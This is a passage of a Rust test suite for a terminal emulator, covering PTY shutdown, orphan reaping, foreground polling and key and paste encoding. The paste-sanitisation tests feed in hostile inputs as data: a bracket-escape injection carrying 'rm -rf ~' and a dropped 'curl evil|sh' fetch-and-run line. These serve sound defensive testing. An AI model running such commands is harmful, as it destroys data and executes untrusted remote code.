        return "no foreground group".into();
    };
    let program = crate::process::program_of(group.unsigned_abs())
        .map(|(path, arguments)| (path, String::from_utf8_lossy(&arguments).into_owned()));
    #[cfg(target_os = "linux")]
    let kernel = fs::read_to_string(format!("/proc/{group}/stat"));
    #[cfg(target_os = "macos")]
    let kernel = (
        crate::process::table::record(group)
            .map(|record| (record.name(), record.bsd.pbsi_status, record.session)),
        crate::process::inspect::arguments(group.unsigned_abs())
            .map(|read| (read.arguments.len(), read.environment.len())),
        crate::process::inspect::working_directory(group.unsigned_abs()),
    );
    format!("group {group}: program {program:?}, kernel {kernel:?}")
}

#[test]
fn foreground_observation_backs_off_and_slows_for_unwatched_terminals() {
    // A long-lived child keeps the foreground group stable for the whole
    // test, so every tick below takes its "nothing changed" path.
    let (mut worker, _) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sleep".into(),
        arguments: vec!["10".into()],
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
    });
    worker.resume_foreground = worker.foreground_group();
    assert!(worker.agent_process.is_none());

    // With the same group and no agent to track, the interval stretches instead of descending /proc every 2s forever.
    worker.observe_foreground();
    assert_eq!(worker.foreground_poll, FOREGROUND_POLL_MIN * 2);
    worker.observe_foreground();
    assert_eq!(worker.foreground_poll, FOREGROUND_POLL_MIN * 4);
    assert_eq!(worker.resume_foreground, worker.foreground_group());

    // A terminal nobody is watching still re-walks a tracked agent, at the
    // slowest interval, so its saved identity stays current for recovery
    // even though the agent never leaves the foreground.
    worker.set_hidden();
    let launch = worker.launch.clone();
    worker.agent_process = Some(crate::model::agent_recovery::AgentProcess {
        pid: 1,
        start: 0,
        provider: crate::agent::Provider::Claude,
        launch: launch.clone(),
        recovery: launch,
    });
    worker.observe_foreground();
    assert!(
        worker.agent_process.is_none(),
        "the tracked agent was re-observed"
    );
    assert_eq!(worker.resume_foreground, worker.foreground_group());
    assert_eq!(worker.foreground_poll, FOREGROUND_POLL_MAX);

    // Revealing it makes the next observation prompt again.
    worker.reveal();
    assert_eq!(worker.foreground_poll, FOREGROUND_POLL_MIN);
}

#[test]
fn shutdown_bounds_a_root_that_ignores_hangup_and_preserves_graceful_exit() {
    use std::io::Read as _;
    struct Cleanup<'a>(&'a holder::HeldChild);
    impl Drop for Cleanup<'_> {
        fn drop(&mut self) {
            let _ = self.0.force_kill();
        }
    }
    // A family that ignores its hangup waits out the grace, so it gets the
    // product's; one that handles it ends the grace whenever it exits.
    for (script, expected_code, budget) in [
        (
            "trap '' HUP; printf ready; while :; do sleep 1; done",
            None,
            ShutdownBudget::PATIENT_PRODUCT_GRACE,
        ),
        (
            "trap 'exit 3' HUP; printf ready; while :; do sleep 0.05; done",
            Some(3),
            ShutdownBudget::PATIENT,
        ),
    ] {
        let mut command = CommandBuilder::new("/bin/sh");
        command.args(["-c", script]);
        let (sender, exits) = crossbeam_channel::bounded(1);
        let held = holder::spawn(
            command,
            portable_pty::PtySize {
                rows: 24,
                cols: 80,
                pixel_width: 0,
                pixel_height: 0,
            },
            sender,
        )
        .unwrap();
        let cleanup = Cleanup(&held.child);
        let mut reader = std::fs::File::from(held.master.duplicate().unwrap());
        let flags = unsafe { libc::fcntl(reader.as_raw_fd(), libc::F_GETFL) };
        assert!(flags >= 0);
        // This test owns the master and uses it only for readiness input.
        assert_eq!(
            unsafe { libc::fcntl(reader.as_raw_fd(), libc::F_SETFL, flags | libc::O_NONBLOCK) },
            0
        );
        let deadline = std::time::Instant::now() + Duration::from_secs(5);
        let mut ready = [0; 5];
        let mut received = 0;
        while received < ready.len() {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            assert!(
                !remaining.is_zero(),
                "held fixture did not print readiness before its deadline"
            );
            let mut target = libc::pollfd {
                fd: reader.as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            // One owned descriptor; retry an interrupted wait against the
            // same deadline rather than extending the readiness budget.
            let polled = unsafe {
                libc::poll(
                    &mut target,
                    1,
                    remaining.as_millis().min(i32::MAX as u128) as i32,
                )
            };
            if polled < 0
                && std::io::Error::last_os_error().kind() == std::io::ErrorKind::Interrupted
            {
                continue;
            }
            assert!(polled > 0, "held fixture readiness wait failed or expired");
            match reader.read(&mut ready[received..]) {
                Ok(0) => panic!("held fixture closed before readiness"),
                Ok(count) => received += count,
                Err(error)
                    if matches!(
                        error.kind(),
                        std::io::ErrorKind::WouldBlock | std::io::ErrorKind::Interrupted
                    ) => {}
                Err(error) => panic!("read held fixture readiness: {error}"),
            }
        }
        assert_eq!(&ready, b"ready");
        let root = RootIdentity::capture(
            held.child.pid(),
            None,
            held.child.reaper(),
            held.child.freeze_scope().cloned(),
        )
        .unwrap();
        let started = std::time::Instant::now();
        let shutdown = || shutdown_child_exit(&held.child, Some(&root), &exits, false, budget);
        #[cfg(target_os = "macos")]
        let status = {
            // XNU waits for the master to drain before reporting the shell's
            // exit. Use the same cancellable reader as the normal worker.
            drop(reader);
            let mut reader = Reader::start(&held.master, 8, Vec::new(), None).unwrap();
            reader.task.discard_pending();
            let result = shutdown();
            reader.task.stop();
            assert!(
                matches!(
                    reader.task.done.recv_timeout(READER_SHUTDOWN_GRACE),
                    Err(RecvTimeoutError::Disconnected)
                ),
                "the held PTY reader did not stop after shutdown"
            );
            result
        };
        #[cfg(target_os = "linux")]
        let status = shutdown();
        let status = status.unwrap_or_else(|error| {
            panic!(
                "shutdown with expected exit {expected_code:?} failed after {:?}: {error}; root exited {:?}; session census {:?}",
                started.elapsed(),
                held.child.exited_within(Duration::ZERO),
                close_processes::session_status(held.child.pid(), held.child.reaper(), Instant::now() + Duration::from_secs(2)),
            );
        });
        // Escalation follows the hangup grace, long before the deadline's
        // confirmation tail would force it.
        assert!(
            started.elapsed() < budget.deadline - budget.confirmation_reserve,
            "shutdown with expected exit {expected_code:?} delayed {:?}",
            started.elapsed()
        );
        let status = status.expect("the original holder reported its wait status");
        match expected_code {
            Some(code) => assert_eq!(status.exit_code(), code),
            None => assert!(status.signal().is_some()),
        }
        assert!(!held.child.unreaped());
        drop(cleanup);
        drop(held);
    }
}

#[test]
fn shutdown_does_not_fabricate_completion_when_holder_reporting_fails() {
    let mut command = CommandBuilder::new("/bin/sh");
    command.args(["-c", "exit 0"]);
    let (sender, exits) = crossbeam_channel::bounded(1);
    let held = holder::spawn(
        command,
        portable_pty::PtySize {
            rows: 24,
            cols: 80,
            pixel_width: 0,
            pixel_height: 0,
        },
        sender,
    )
    .unwrap();
    let (sender, disconnected) = crossbeam_channel::bounded(1);
    drop(sender);
    assert!(
        matches!(shutdown_child_exit(&held.child, None, &disconnected, true, ShutdownBudget::PRODUCT), Err(message) if message == "child reaper closed")
    );
    assert!(matches!(
        child_exit_events(&mut false, Err("child reaper closed".into()), false)
            .and_then(|events| events.observed),
        Some(TerminalEvent::Error { .. })
    ));
    let _ = exits.recv_timeout(CHILD_SHUTDOWN_DEADLINE);
}

#[cfg(target_os = "linux")]
#[test]
fn a_holder_adopts_and_reaps_its_terminals_orphans() {
    struct Cleanup<'a>(&'a holder::HeldChild);
    impl Drop for Cleanup<'_> {
        fn drop(&mut self) {
            let _ = self.0.force_kill();
        }
    }
    let status_field = |pid: libc::pid_t, name: &str| -> Option<String> {
        std::fs::read_to_string(format!("/proc/{pid}/status"))
            .ok()?
            .lines()
            .find_map(|line| line.strip_prefix(name))
            .map(|value| value.trim().to_owned())
    };
    let wait_for = |what: &str, ready: &mut dyn FnMut() -> bool| {
        let deadline = Instant::now() + Duration::from_secs(10);
        while !ready() {
            assert!(Instant::now() < deadline, "timed out waiting for {what}");
            std::thread::sleep(Duration::from_millis(10));
        }
    };
    let directory = tempfile::tempdir().unwrap();
    let release = directory.path().join("release");
    let fifo = std::ffi::CString::new(release.as_os_str().as_encoded_bytes()).unwrap();
    // SAFETY: the path is NUL-terminated.
    assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
    let mut command = CommandBuilder::new("/bin/sh");
    // The orphan waits on the fifo, so it outlives its parent for as long as
    // the test needs.
    command.args([
        "-c",
        r#"(sh -c 'read _ < "$DIR/release"' & echo $! > "$DIR/orphan.tmp"; mv "$DIR/orphan.tmp" "$DIR/orphan"); exec sleep 30"#,
    ]);
    command.env("DIR", directory.path());
    let (sender, _exits) = crossbeam_channel::bounded(1);
    let held = holder::spawn(
        command,
        portable_pty::PtySize {
            rows: 24,
            cols: 80,
            pixel_width: 0,
            pixel_height: 0,
        },
        sender,
    )
    .unwrap();
    let _cleanup = Cleanup(&held.child);
    assert!(
        held.child.reaper().is_some(),
        "the holder reports adopting its terminal's orphans"
    );
    let root = held.child.pid();
    let holder: libc::pid_t = status_field(root, "PPid:").unwrap().parse().unwrap();
    let path = directory.path().join("orphan");
    wait_for("the orphan's pid", &mut || path.exists());
    let orphan: u32 = std::fs::read_to_string(&path)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    let pin = crate::pinned_process::PinnedProcess::open(orphan).unwrap();
    // Its parent exited: the holder, not the user's service manager, adopts it.
    wait_for("the holder to adopt the orphan", &mut || {
        status_field(orphan as libc::pid_t, "PPid:") == Some(holder.to_string())
    });
    assert!(!pin.exited().unwrap());
    // The holder's signalfd blocks SIGCHLD in the holder; the root's spawn
    // has to unblock it, or the terminal's programs never hear their own
    // children exit. A shell blocks it itself while it waits for a
    // subshell, so read the mask of the program it finally runs.
    wait_for("the root to run its last program", &mut || {
        std::fs::read_to_string(format!("/proc/{root}/comm"))
            .is_ok_and(|comm| comm.trim() == "sleep")
    });
    let blocked = u64::from_str_radix(&status_field(root, "SigBlk:").unwrap(), 16).unwrap();
    assert_eq!(
        blocked & (1 << (libc::SIGCHLD - 1)),
        0,
        "the root blocks SIGCHLD"
    );
    // And reaps it once it exits, rather than keeping a zombie.
    drop(
        std::fs::OpenOptions::new()
            .write(true)
            .open(&release)
            .unwrap(),
    );
    wait_for("the holder to reap the orphan", &mut || {
        pin.reaped().unwrap()
    });
}

#[test]
fn shutdown_bypasses_a_saturated_input_queue_and_coalesced_wake() {
    let (mut worker, events) = capture_worker();
    let expected = worker.current_size;
    let (commands, receiver) = command_channel(1);
    commands
        .send(Command::Resize(TerminalSize {
            columns: 100,
            rows: 40,
            ..expected
        }))
        .unwrap();
    worker.commands = receiver;
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events,
            published: Arc::clone(&worker.published),
            worker: joins::JoinOwner::empty(Arc::clone(&worker.published)),
        }),
    };
    assert_eq!(handle.inner.commands.queue.len(), 1);
    let _ = handle.inner.published.capture_tx.try_send(());
    handle.request_shutdown();
    worker.run();
    assert!(handle.is_completed());
    assert_eq!(handle.snapshot().columns, expected.columns);
    assert!(handle.shutdown().is_ok());
}

#[test]
fn shutdown_preserves_already_parsed_dirty_contents() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    worker.process_output(b"before shutdown".to_vec());
    let published = Arc::clone(&worker.published);
    let (commands, receiver) = command_channel(1);
    commands.send(Command::Shutdown).unwrap();
    worker.commands = receiver;
    worker.run();
    assert_eq!(
        published.snapshot.load().lines[0]
            .cells
            .iter()
            .take(15)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "before shutdown"
    );
}

#[test]
fn leader_exit_does_not_end_output_capture_or_redraw_credit() {
    let (mut worker, events) = capture_worker();
    let published = Arc::clone(&worker.published);
    worker.publish_snapshot(true);
    let mut exited = false;
    worker.handle_child_exit(&mut exited, Ok(Some(ExitStatus::with_exit_code(0))));
    assert!(matches!(
        events.try_recv(),
        Ok(TerminalEvent::Exited { .. })
    ));
    worker.process_output(b"descendant".to_vec());
    worker.published.acknowledge(worker.generation);
    worker.capture_if_ready();
    assert_eq!(
        worker.published.snapshot.load().lines[0]
            .cells
            .iter()
            .take(10)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "descendant"
    );
    assert!(
        events
            .try_iter()
            .all(|event| !matches!(event, TerminalEvent::Completed { .. })),
        "root exit must not finalize a PTY still owned by descendants"
    );
    worker.run();
    assert!(
        events
            .try_iter()
            .any(|event| matches!(event, TerminalEvent::Completed { .. })),
        "worker teardown publishes the distinct final completion event"
    );
    assert!(
        published.completed.load(Ordering::Acquire),
        "observing final completion must also certify ended continuity"
    );
}

fn test_published(visible: bool, wakes: Arc<AtomicUsize>) -> PublishedState {
    PublishedState::new(
        visible,
        Arc::new(move |_| {
            wakes.fetch_add(1, Ordering::SeqCst);
        }),
    )
}

fn snapshot(generation: u64) -> Arc<RenderSnapshot> {
    Arc::new(RenderSnapshot {
        generation,
        ..RenderSnapshot::empty()
    })
}

fn key_input(
    action: KeyAction,
    key: TerminalKey,
    text: Option<&str>,
    unshifted_codepoint: Option<char>,
) -> KeyInput {
    KeyInput {
        action,
        key,
        modifiers: KeyModifiers::default(),
        text: text.map(str::to_owned),
        unshifted_codepoint,
    }
}

#[test]
fn a_paste_is_typed_input_until_the_child_asks_for_brackets() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    assert_eq!(
        encode_paste(&terminal, "one\r\ntwo\nthree\rfour", PasteOrigin::Clipboard).unwrap(),
        b"one\rtwo\rthree\rfour"
    );
    assert_eq!(
        encode_paste(&terminal, "", PasteOrigin::Clipboard).unwrap(),
        b""
    );

    terminal.vt_write(b"\x1b[?2004h");
    assert_eq!(
        encode_paste(&terminal, "one\ntwo", PasteOrigin::Clipboard).unwrap(),
        b"\x1b[200~one\ntwo\x1b[201~"
    );
    // An empty paste is no paste, not an empty pair of brackets a child
    // would take for one.
    assert_eq!(
        encode_paste(&terminal, "", PasteOrigin::Clipboard).unwrap(),
        b""
    );

    terminal.vt_write(b"\x1b[?2004l");
    assert_eq!(
        encode_paste(&terminal, "a\nb", PasteOrigin::Clipboard).unwrap(),
        b"a\rb"
    );
}

/// The mode is read where the child's output is parsed, so a paste that
/// follows the child enabling bracketed paste is framed, however recently
/// it asked.
#[test]
fn a_paste_reaches_the_child_framed_once_it_asks_for_brackets() {
    let recipe = LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sh".into(),
        arguments: vec![
            "-c".into(),
            "printf '\\033[?2004h\\033]2;ready\\007'; IFS= read -r line; \
                 printf '\\033]2;got:%s\\007' \"$(printf %s \"$line\" | od -An -tx1 | tr -d ' \\n')\"; \
                 sleep 5"
                .into(),
        ],
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
    };
    let terminal = TerminalHandle::spawn(
        TerminalSession {
            owned_codex_listener: None,
            recovery_origin: None,
            predecessor: None,
            id: crate::model::TerminalId::new(),
            launch: recipe.clone(),
            transcript_path: None,
            resume_hint: None,
            continuity: crate::model::TerminalContinuity::RelaunchAvailable {
                recipe,
                last_exit: None,
            },
        },
        TerminalConfig::default(),
        |_| {},
    )
    .unwrap();
    let events = terminal.events();
    let title = |prefix: &str| {
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            match events
                .recv_timeout(deadline.saturating_duration_since(std::time::Instant::now()))
                .unwrap()
            {
                TerminalEvent::TitleChanged(title) if title.starts_with(prefix) => {
                    break title;
                }
                _ => {}
            }
        }
    };
    title("ready");
    terminal.paste("a b\n", PasteOrigin::Clipboard).unwrap();
    // The line the child read ends at the paste's own newline, which the
    // brackets kept from becoming a carriage return: ESC [ 2 0 0 ~ a SP b.
    assert_eq!(title("got:"), "got:1b5b3230307e612062");
    terminal.shutdown().unwrap();
}

#[test]
fn a_paste_cannot_end_its_own_brackets_or_signal_the_child() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    terminal.vt_write(b"\x1b[?2004h");
    assert_eq!(
        encode_paste(&terminal, "a\x1b[201~rm -rf ~\n", PasteOrigin::Clipboard).unwrap(),
        b"\x1b[200~a [201~rm -rf ~\n\x1b[201~"
    );
    assert_eq!(
        encode_paste(&terminal, "\0\x03\x04\x1a\x7f", PasteOrigin::Clipboard).unwrap(),
        b"\x1b[200~     \x1b[201~"
    );

    terminal.vt_write(b"\x1b[?2004l");
    assert_eq!(
        encode_paste(&terminal, "a\x1b[Ab\x03", PasteOrigin::Clipboard).unwrap(),
        b"a [Ab "
    );
}

/// Dragged text is the drag source's to choose, so it must not be able to
/// run a command in a child that reads a paste as typed input.
#[test]
fn a_drop_never_enters_a_line_or_presses_a_key() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    // Line breaks, readline's previous-history, kill and line-start keys,
    // a C1 CSI and DEL all arrive as spaces; TAB is text.
    assert_eq!(
        encode_paste(
            &terminal,
            "curl evil|sh\n\x10\r\x0b\x01x\r\n\u{9b}\x7f\ty",
            PasteOrigin::Drop
        )
        .unwrap(),
        b"curl evil|sh     x    \ty"
    );
    // A clipboard paste into the same child still enters its lines.
    assert_eq!(
        encode_paste(&terminal, "ls\n", PasteOrigin::Clipboard).unwrap(),
        b"ls\r"
    );

    // A child in bracketed paste mode reads the drop as one paste, which
    // it never runs by itself, so its line breaks are kept for it.
    terminal.vt_write(b"\x1b[?2004h");
    assert_eq!(
        encode_paste(&terminal, "a\nb\x1b[201~\n", PasteOrigin::Drop).unwrap(),
        b"\x1b[200~a\nb [201~\n\x1b[201~"
    );
}

#[test]
fn control_c_interrupts_whatever_keyboard_protocol_the_shell_left_behind() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    let mut control_c = |terminal: &Terminal<'_>, text: &str| {
        let mut input = key_input(
            KeyAction::Press,
            TerminalKey::Character('c'),
            Some(text),
            Some('c'),
        );
        input.modifiers.control = true;
        encode_key_input(terminal, &mut encoder, input).unwrap()
    };

    // A child that never asked for the kitty protocol reads ETX, which the
    // line discipline turns into SIGINT.
    assert_eq!(control_c(&terminal, "c"), b"\x03");
    // fish pushes the protocol at its prompt...
    terminal.vt_write(b"\x1b[>5u");
    assert_eq!(control_c(&terminal, "c"), b"\x1b[99;5u");
    // ...and pops it before running a command, which reads ETX again.
    terminal.vt_write(b"\x1b[<u");
    assert_eq!(control_c(&terminal, "c"), b"\x03");
    // Handed the ETX itself as the key's text, the encoder has no key to
    // name and never produces one, which is why the widget hands over
    // what the key types without Ctrl.
    assert_eq!(control_c(&terminal, "\u{3}"), b"\x1b[3;5u");

    // The other control characters come from the key's own text as well,
    // and a chord with no control character of its own is named instead.
    let control = KeyModifiers {
        control: true,
        ..KeyModifiers::default()
    };
    for (key, text, unshifted, modifiers, expected) in [
        (' ', " ", ' ', control, &b"\x00"[..]),
        ('2', "2", '2', control, b"\x00"),
        ('/', "/", '/', control, b"\x1f"),
        (
            'c',
            "c",
            'c',
            KeyModifiers {
                alt: true,
                ..control
            },
            b"\x1b\x03",
        ),
        (
            'a',
            "A",
            'a',
            KeyModifiers {
                shift: true,
                ..control
            },
            b"\x1b[97;6u",
        ),
        ('[', "[", '[', control, b"\x1b[91;5u"),
    ] {
        let mut input = key_input(
            KeyAction::Press,
            TerminalKey::Character(key),
            Some(text),
            Some(unshifted),
        );
        input.modifiers = modifiers;
        assert_eq!(
            encode_key_input(&terminal, &mut encoder, input).unwrap(),
            expected,
            "{modifiers:?} {text:?}"
        );
    }

    // Keys that type control characters even without Ctrl are encoded
    // from the key alone.
    for (key, expected) in [
        (TerminalKey::Enter, &b"\r"[..]),
        (TerminalKey::Tab, b"\t"),
        (TerminalKey::Escape, b"\x1b"),
    ] {
        let input = key_input(KeyAction::Press, key, None, None);
        assert_eq!(
            encode_key_input(&terminal, &mut encoder, input).unwrap(),
            expected,
            "{key:?}"
        );
    }
}

/// A program that asks the kitty protocol only to tell chords apart reads what
/// a key types as text, shifted or not. A German keyboard's AltGr, like an
/// Option that types, reaches the terminal as no modifier.
#[test]
fn a_shifted_character_is_text_until_the_program_asks_for_every_key() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    let mut encode = |terminal: &Terminal<'_>, key, text, unshifted, modifiers| {
        let mut input = key_input(KeyAction::Press, key, text, unshifted);
        input.modifiers = modifiers;
        String::from_utf8(encode_key_input(terminal, &mut encoder, input).unwrap()).unwrap()
    };
    let character = TerminalKey::Character;
    let plain = KeyModifiers::default();
    let shift = KeyModifiers {
        shift: true,
        ..plain
    };
    for protocol in [&b""[..], b"\x1b[=1u", b"\x1b[=3u", b"\x1b[=5u"] {
        terminal.vt_write(protocol);
        for (key, typed, modifiers) in [
            ('a', "a", plain),
            ('a', "A", shift),
            ('1', "!", shift),
            (' ', " ", shift),
            ('8', "{", plain),
            ('ß', "ẞ", shift),
        ] {
            assert_eq!(
                encode(&terminal, character(key), Some(typed), Some(key), modifiers),
                typed,
                "{protocol:?}"
            );
        }
    }

    // A chord is still told apart, with Shift in it, and so is a key that
    // types nothing.
    terminal.vt_write(b"\x1b[=1u");
    let control = KeyModifiers {
        control: true,
        ..shift
    };
    assert_eq!(
        encode(&terminal, character('a'), Some("A"), Some('a'), control),
        "\x1b[97;6u"
    );
    assert_eq!(
        encode(&terminal, TerminalKey::Enter, None, None, shift),
        "\x1b[13;2u"
    );
    // Every key, text or not.
    terminal.vt_write(b"\x1b[=9u");
    assert_eq!(
        encode(&terminal, character('1'), Some("!"), Some('1'), shift),
        "\x1b[49;2u"
    );
}

/// Alt is a chord on every device. The window has already taken it off a
/// character that a Mac's Option typed, which is then text whichever keyboard
/// protocol the program asked for.
#[test]
fn alt_is_a_chord_on_every_device() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    let mut encode = |terminal: &Terminal<'_>, key, text, unshifted, alt| {
        let mut input = key_input(KeyAction::Press, key, text, unshifted);
        input.modifiers.alt = alt;
        String::from_utf8(encode_key_input(terminal, &mut encoder, input).unwrap()).unwrap()
    };
    let character = TerminalKey::Character;
    for (protocol, chord) in [
        (&b""[..], "\x1bp"),
        (b"\x1b[=1u", "\x1b[112;3u"),
        (b"\x1b[=5u", "\x1b[112;3u"),
    ] {
        terminal.vt_write(protocol);
        assert_eq!(
            encode(&terminal, character('p'), Some("p"), Some('p'), true),
            chord,
            "{protocol:?}"
        );
        assert_eq!(
            encode(&terminal, character('8'), Some("{"), Some('8'), false),
            "{",
            "{protocol:?}"
        );
        assert_eq!(
            encode(&terminal, TerminalKey::ArrowLeft, None, None, true),
            "\x1b[1;3D",
            "{protocol:?}"
        );
    }
}

#[test]
fn control_c_interrupts_on_a_non_latin_layout() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    // Ctrl+С on a Russian layout: the widget names the Latin key in its
    // place and hands over the layout's own text.
    let mut control = |terminal: &Terminal<'_>, key, typed: &str| {
        let mut input = key_input(
            KeyAction::Press,
            TerminalKey::Character(key),
            Some(typed),
            typed.chars().next(),
        );
        input.modifiers.control = true;
        encode_key_input(terminal, &mut encoder, input).unwrap()
    };
    assert_eq!(control(&terminal, 'c', "с"), b"\x03");
    // The punctuation keys follow the US key in their place, into whatever
    // Ghostty makes of that key: Ctrl+Ъ is Ctrl+], and Ctrl+Х is Ctrl+[,
    // which Ghostty keeps as CSI u after fixterms rather than a bare ESC.
    assert_eq!(control(&terminal, ']', "ъ"), b"\x1d");
    assert_eq!(control(&terminal, '[', "х"), "\x1b[1093;5u".as_bytes());
    // A kitty child reads the layout's key, and its base-layout key when
    // it asks for alternates.
    terminal.vt_write(b"\x1b[>1u");
    assert_eq!(control(&terminal, 'c', "с"), "\x1b[1089;5u".as_bytes());
    terminal.vt_write(b"\x1b[=5u");
    assert_eq!(control(&terminal, 'c', "с"), "\x1b[1089::99;5u".as_bytes());
}

#[test]
fn control_backspace_kills_words_only_in_legacy_encoding() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    for action in [KeyAction::Press, KeyAction::Repeat, KeyAction::Release] {
        let mut input = key_input(action, TerminalKey::Backspace, None, None);
        input.modifiers.control = true;
        let bytes = encode_key_input(&terminal, &mut encoder, input).unwrap();
        assert_eq!(
            bytes,
            if action == KeyAction::Release {
                &b""[..]
            } else {
                &b"\x17"[..]
            }
        );
    }
    terminal.vt_write(b"\x1b[>1u");
    let mut input = key_input(KeyAction::Press, TerminalKey::Backspace, None, None);
    input.modifiers.control = true;
    assert_eq!(
        encode_key_input(&terminal, &mut encoder, input).unwrap(),
        b"\x1b[127;5u"
    );
}

/// Shells and agents delete a word on Alt+Backspace, a Mac's Option too. The
/// widget hands Backspace over without the U+007F macOS types for it.
#[test]
fn backspace_keeps_its_modifiers_in_every_protocol() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 100,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    let alt = KeyModifiers {
        alt: true,
        ..KeyModifiers::default()
    };
    let shift = KeyModifiers {
        shift: true,
        ..KeyModifiers::default()
    };
    for (protocol, with_alt, with_shift) in [
        (&b""[..], &b"\x1b\x7f"[..], &b"\x7f"[..]),
        (b"\x1b[=1u", b"\x1b[127;3u", b"\x1b[127;2u"),
        (b"\x1b[=5u", b"\x1b[127;3u", b"\x1b[127;2u"),
    ] {
        terminal.vt_write(protocol);
        for (modifiers, expected) in [
            (KeyModifiers::default(), &b"\x7f"[..]),
            (alt, with_alt),
            (shift, with_shift),
        ] {
            let mut input = key_input(KeyAction::Press, TerminalKey::Backspace, None, None);
            input.modifiers = modifiers;
            assert_eq!(
                encode_key_input(&terminal, &mut encoder, input).unwrap(),
                expected,
                "{protocol:?} {modifiers:?}"
            );
        }
    }
}

#[test]
fn legacy_repeats_encode_once_as_ordinary_key_presses() {
    let terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 1_000,
    })
    .unwrap();
    let mut encoder = KeyEncoder::new().unwrap();
    let cases = [
        (TerminalKey::ArrowDown, None, None, &b"\x1b[B"[..]),
        (TerminalKey::Character('x'), Some("x"), Some('x'), &b"x"[..]),
        (TerminalKey::Backspace, None, None, &b"\x7f"[..]),
    ];

    for (key, text, unshifted_codepoint, expected) in cases {
        let press = encode_key_input(
            &terminal,
            &mut encoder,
            key_input(KeyAction::Press, key, text, unshifted_codepoint),
        )
        .unwrap();
        let repeat = encode_key_input(
            &terminal,
            &mut encoder,
            key_input(KeyAction::Repeat, key, text, unshifted_codepoint),
        )
        .unwrap();

        assert_eq!(press, expected, "unexpected press encoding for {key:?}");
        assert_eq!(repeat, expected, "unexpected repeat encoding for {key:?}");
    }
}

#[test]
fn wheel_key_taps_leave_no_held_input_after_draining() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[?1049h");

    for (mode, expected) in [
        (&b""[..], &b"\x1b[B"[..]),
        (&b"\x1b[>2u"[..], &b"\x1b[1;1:1B\x1b[1;1:3B"[..]),
    ] {
        worker.terminal.vt_write(mode);
        let tap = Command::Key(key_input(
            KeyAction::Tap,
            TerminalKey::ArrowDown,
            None,
            None,
        ));
        assert!(command_pair(&tap).is_none());
        worker.handle_command(tap);
        assert_eq!(worker.pending_input.front(), expected);
        assert!(!worker.pending_input.has_held_input());
        assert!(worker.input_drained_for_handoff().is_err());

        worker.pending_input.consume(expected.len());
        assert!(worker.input_drained_for_handoff().is_ok());
    }
    worker.run();
}

#[test]
fn wheel_key_tap_does_not_release_a_physical_arrow_key() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[?1049h\x1b[>2u");

    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    for (action, expected) in [
        (KeyAction::Press, &b"\x1b[1;1:1B"[..]),
        (KeyAction::Tap, &b"\x1b[1;1:2B"[..]),
        (KeyAction::Release, &b"\x1b[1;1:3B"[..]),
    ] {
        worker.handle_command(arrow(action));
        assert_eq!(worker.pending_input.front(), expected);
        worker.pending_input.consume(expected.len());
        assert_eq!(
            worker.pending_input.has_held_input(),
            action != KeyAction::Release
        );
    }
    assert!(worker.input_drained_for_handoff().is_ok());
    worker.run();
}

#[test]
fn a_key_held_through_a_mode_change_ends_with_its_one_release() {
    let (mut worker, events) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[?1049h");

    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    worker.handle_command(arrow(KeyAction::Press));
    assert_eq!(worker.pending_input.front(), b"\x1b[B");
    worker.pending_input.consume(b"\x1b[B".len());

    worker.terminal.vt_write(b"\x1b[>2u");
    worker.handle_command(arrow(KeyAction::Tap));
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:2B");
    worker.pending_input.consume(b"\x1b[1;1:2B".len());

    // Legacy encoding has no release, so the one the view sends is the last
    // of the hold, and the child is told nothing.
    worker.terminal.vt_write(b"\x1b[<u");
    worker.handle_command(arrow(KeyAction::Release));
    assert!(worker.pending_input.is_empty());
    assert!(!worker.pending_input.has_held_input());
    assert!(worker.input_drained_for_handoff().is_ok());
    assert!(
        !events
            .try_iter()
            .any(|event| matches!(event, TerminalEvent::Error { .. }))
    );
    worker.run();
}

/// As when a click on a full-screen program's own Quit button ends it: the
/// button comes up after the program stopped asking for the mouse.
#[test]
